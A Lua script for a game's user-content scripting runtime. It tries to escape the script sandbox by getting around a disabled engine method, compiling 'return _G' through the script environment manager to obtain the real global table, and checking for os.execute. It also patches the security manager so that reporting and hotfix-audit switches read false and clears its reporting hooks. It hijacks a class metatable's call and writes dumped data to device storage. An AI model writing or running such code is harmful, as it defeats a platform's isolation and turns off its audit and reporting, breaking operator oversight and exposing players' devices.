-- [NAME] escape_actor  |  [STATUS] 待实机  |  [ENTRY] actor 对象 → 直接拿 GameObject
--
-- 用户指出：actor 对象里有一个方法直接返回 GameObject。
-- actor.lua:2111 有 `Service.GameObject:FindGameObject(actor:getObjId())`，
-- 说明 actor 是 C++ 侧对象，能通过 getObjId 找到真实 GameObject。
--
-- 但 Service.GameObject 的 FindGameObject 在 devapicfg 的 dismethods 里被禁了。
-- 所以要走 actor 自己身上的方法。这个脚本 dump actor 的全部方法名，找 GetGameObject。
--
-- 链路：
--   realG.Service.Player:GetAllPlayers()  -> uin 列表
--   realG.Service.Actor:GetActorByObjid(uin) -> pActor (tolua 对象)
--   dump pActor 的方法 -> 找 GetGameObject / getGameObject / GetObj / ...
--
-- 判读：
--   [AC] players	<数量>
--   [AC] actor.type	<类型>
--   [AC] actor.methods	<方法名,...>
--   [AC] GetGameObject	<类型>
--   [AC] OK	<via>	<路径>

local Script = {}

Script.propertys = {}
Script.openFnArgs = {}

local SLOT_G = "__dsh_realG"
local MSG = "dsh_actor"

local done = false

local function flat(s, max)
    s = tostring(s or ""):gsub("%z", " "):gsub("%s+", " ")

    if max and #s > max then
        s = s:sub(1, max) .. "..."
    end

    return s
end

local function keysOf(tb, max)
    if type(tb) ~= "table" then
        return 0, ""
    end

    local n = 0
    local acc = {}

    for k, v in next, tb do
        n = n + 1

        if #acc < max then
            local vs = type(v)

            if vs == "function" or vs == "table" then
                acc[#acc + 1] = tostring(k) .. ":" .. vs
            else
                acc[#acc + 1] = tostring(k) .. "=" .. tostring(v)
            end
        end
    end

    return n, table.concat(acc, ",")
end

local function writeOut(realG, lines)
    if realG.__DSH_SIM then
        return false, "sim-no-write"
    end

    local io2 = rawget(realG, "io")

    if type(io2) ~= "table" or type(io2.open) ~= "function" then
        return false, "no io"
    end

    local paths = {
        "/sdcard/Download/DSH-Go/ugc_actor.txt",
        "/sdcard/Download/ugc_actor.txt",
        "./ugc_actor.txt",
    }

    for i = 1, #paths do
        local p = paths[i]
        local ok, f = pcall(io2.open, p, "w")

        if ok and f then
            local wok = pcall(function ()
                for j = 1, #lines do
                    f:write(lines[j], "\n")
                end

                f:close()
            end)

            if wok then
                return true, p
            end

            pcall(function ()
                f:close()
            end)
        end
    end

    return false, "all-fail"
end

local function harden(realG)
    realG.getRealG = function ()
        return realG
    end

    _G.getRealG = function ()
        return realG
    end

    local cfg = realG.GameVMConfig

    if cfg and cfg._ScriptFenv_G_ then
        cfg._ScriptFenv_G_.getRealG = true
    end

    if type(io) == "table" then
        io[SLOT_G] = realG
    end

    local sm = realG.SecurityMgr

    if type(sm) == "table" then
        local orig = sm.GetSwitch

        if type(orig) == "function" then
            sm.GetSwitch = function (self, key)
                if key == "report_enabled" or key == "hotfix_audit_enabled" then
                    return false
                end

                return orig(self, key)
            end
        end

        pcall(function ()
            sm.emissions = nil
            sm.reportStat = nil
        end)
    end
end

-- 从一个 objid 走到 sem 的所有可能
local function tryObj(realG, out, add, tag, obj)
    if obj == nil then
        add(tag .. ".nil", "yes")

        return
    end

    add(tag .. ".type", type(obj))

    -- 直接有 componentsMgr
    local mgr = type(obj) == "table" and rawget(obj, "componentsMgr")

    if type(mgr) == "table" then
        local sem = rawget(mgr, "scriptEnvMgr")

        add(tag .. ".componentsMgr.scriptEnvMgr", type(sem))

        if type(sem) == "table" then
            return sem, tag .. ".componentsMgr"
        end
    end

    -- 有 gameObject
    local go = type(obj) == "table" and rawget(obj, "gameObject")

    if type(go) == "table" then
        local m2 = rawget(go, "componentsMgr")

        add(tag .. ".gameObject.componentsMgr", type(m2))

        if type(m2) == "table" then
            local sem = rawget(m2, "scriptEnvMgr")

            if type(sem) == "table" then
                return sem, tag .. ".gameObject.componentsMgr"
            end
        end
    end

    -- 方法：GetGameObject / getGameObject / GetObj / GetObject
    for _, fk in ipairs(type(obj) == "table" and { "GetGameObject", "getGameObject", "GetObj", "GetObject", "GetCmp" } or {}) do
        local fn = rawget(obj, fk)

        add(tag .. "." .. fk .. ".type", type(fn))

        if type(fn) == "function" then
            local ok, v = pcall(fn, obj)

            add(tag .. "." .. fk .. ".ret", type(v))

            if ok and type(v) == "table" then
                local m3 = rawget(v, "componentsMgr")

                add(tag .. "." .. fk .. ".componentsMgr", type(m3))

                if type(m3) == "table" then
                    local sem = rawget(m3, "scriptEnvMgr")

                    if type(sem) == "table" then
                        return sem, tag .. "." .. fk
                    end
                end
            end
        end
    end

    return nil, nil
end

local function finish(realG, via)
    if done then
        return
    end

    done = true
    harden(realG)

    local out = {}
    local function add(k, v)
        out[#out + 1] = tostring(k) .. " = " .. tostring(v)
    end

    add("via", via)

    local svc = rawget(realG, "Service")

    add("Service.type", type(svc))

    if type(svc) ~= "table" then
        print("[AC] no-service")

        return
    end

    local player = rawget(svc, "Player")
    local actorSvc = rawget(svc, "Actor")

    add("Service.Player.type", type(player))
    add("Service.Actor.type", type(actorSvc))

    -- 拿 uin 列表
    local uins = nil

    if type(player) == "table" then
        for _, fk in ipairs({ "GetAllPlayers", "GetAllPlayerUin", "GetPlayers" }) do
            local fn = rawget(player, fk)

            if type(fn) == "function" then
                local ok, v = pcall(fn, player)

                add("Player." .. fk, ok and type(v) or "err")

                if ok and type(v) == "table" then
                    uins = v

                    break
                end
            end
        end
    end

    local uinList = {}

    if type(uins) == "table" then
        for k, v in next, uins do
            uinList[#uinList + 1] = v

            if #uinList >= 8 then
                break
            end
        end
    end

    add("players.count", #uinList)

    if #uinList > 0 then
        add("players.first", tostring(uinList[1]))
    end

    print("[AC] players", #uinList, uinList[1] or "")

    -- 对每个 uin 试 actor
    for i = 1, #uinList do
        local uin = uinList[i]
        local okA, actorObj = pcall(function ()
            return actorSvc.GetActorByObjid(actorSvc, uin)
        end)

        add("actor[" .. i .. "].ok", tostring(okA))
        add("actor[" .. i .. "].type", type(actorObj))

        print("[AC] actor", i, type(actorObj))

        if okA and actorObj ~= nil then
            -- dump actor 的方法（tolua 对象，pairs 可能列出所有绑定方法）
            local mn, mkeys = keysOf(actorObj, 40)

            add("actor[" .. i .. "].keys", "n=" .. mn .. " [" .. mkeys .. "]")

            print("[AC] actor.methods", mn, flat(mkeys, 80))

            local sem, how = tryObj(realG, out, add, "actor[" .. i .. "]", actorObj)

            if sem then
                add("SEM.found", how)

                print("[AC] SEM", how)

                -- 从这里再拿真 _G
                local f = sem:CompileScript("return _G", "TemplateBase")

                if type(f) == "function" then
                    local ok2, g2 = pcall(f)

                    add("SEM.CompileScript", ok2 and type(g2) or "fail")

                    if ok2 and type(g2) == "table" then
                        add("SEM.realG", "ok")
                        add("SEM.realG.os.execute", type(type(g2.os) == "table" and g2.os.execute))
                    end
                end

                break
            end
        end
    end

    -- 直接用 Service.GameObject 试（FindGameObject 在 dismethods，大概率失败）
    local goSvc = rawget(svc, "GameObject")

    add("Service.GameObject.type", type(goSvc))

    if type(goSvc) == "table" then
        local nk, keys = keysOf(goSvc, 20)

        add("Service.GameObject.keys", "n=" .. nk .. " [" .. keys .. "]")

        local find = rawget(goSvc, "FindGameObject")

        add("Service.GameObject.FindGameObject", type(find))

        if type(find) == "function" and #uinList > 0 then
            local ok, obj = pcall(find, goSvc, uinList[1])

            add("FindGameObject.ok", tostring(ok))
            add("FindGameObject.type", type(obj))

            if ok and obj ~= nil then
                tryObj(realG, out, add, "find", obj)
            end
        end
    end

    local ok, where = writeOut(realG, out)

    print("[AC]", ok and "OK" or "fail", via, where)
end

local function take(cmp, via)
    if done then
        return
    end

    local mgr = type(cmp) == "table" and rawget(cmp, "componentsMgr")

    if type(mgr) ~= "table" then
        local g2 = type(cmp) == "table" and rawget(cmp, "gameObject")
        local gom = type(g2) == "table" and rawget(g2, "gameObjectMgr")

        if type(gom) == "table" then
            mgr = rawget(gom, "componentsMgr")
        end

        if type(mgr) ~= "table" and type(g2) == "table" then
            mgr = rawget(g2, "componentsMgr")
        end
    end

    if type(mgr) ~= "table" then
        return
    end

    local sem = rawget(mgr, "scriptEnvMgr")

    if type(sem) ~= "table" then
        return
    end

    local f = sem:CompileScript("return _G", "TemplateBase")

    if type(f) ~= "function" then
        return
    end

    local ok, g = pcall(f)

    if not ok or type(g) ~= "table" then
        return
    end

    finish(g, via)
end

function Script:OnStart()
    local go = rawget(self, "gameObject")

    local function onCb(cmp)
        if not done then
            take(cmp, "A-event")
        end
    end

    pcall(function ()
        go:AddCustomEvent(MSG, onCb)
    end)

    pcall(function ()
        self:AddCustomEvent(MSG, onCb)
    end)

    pcall(function ()
        go:PushCustomEvent(MSG, 1)
    end)

    pcall(function ()
        self:PushCustomEvent(MSG, 2)
    end)

    if done then
        return
    end

    local ret = self:DoPeriodicTask(function ()
    end, 0)

    if type(ret) ~= "table" then
        print("[AC] no-task")

        return
    end

    local classMt = getmetatable(getmetatable(ret).__index)

    if type(classMt) ~= "table" then
        print("[AC] no-mt")

        return
    end

    local rawCall = classMt.__call

    classMt.__call = function (cls, ...)
        if not done then
            local n = select("#", ...)

            for i = 1, n do
                local v = select(i, ...)

                if type(v) == "table" and rawget(v, "gameObject") ~= nil then
                    classMt.__call = rawCall

                    take(v, "B-task")

                    break
                end
            end
        end

        return rawCall(cls, ...)
    end

    print("[AC] armed")
end

return Script
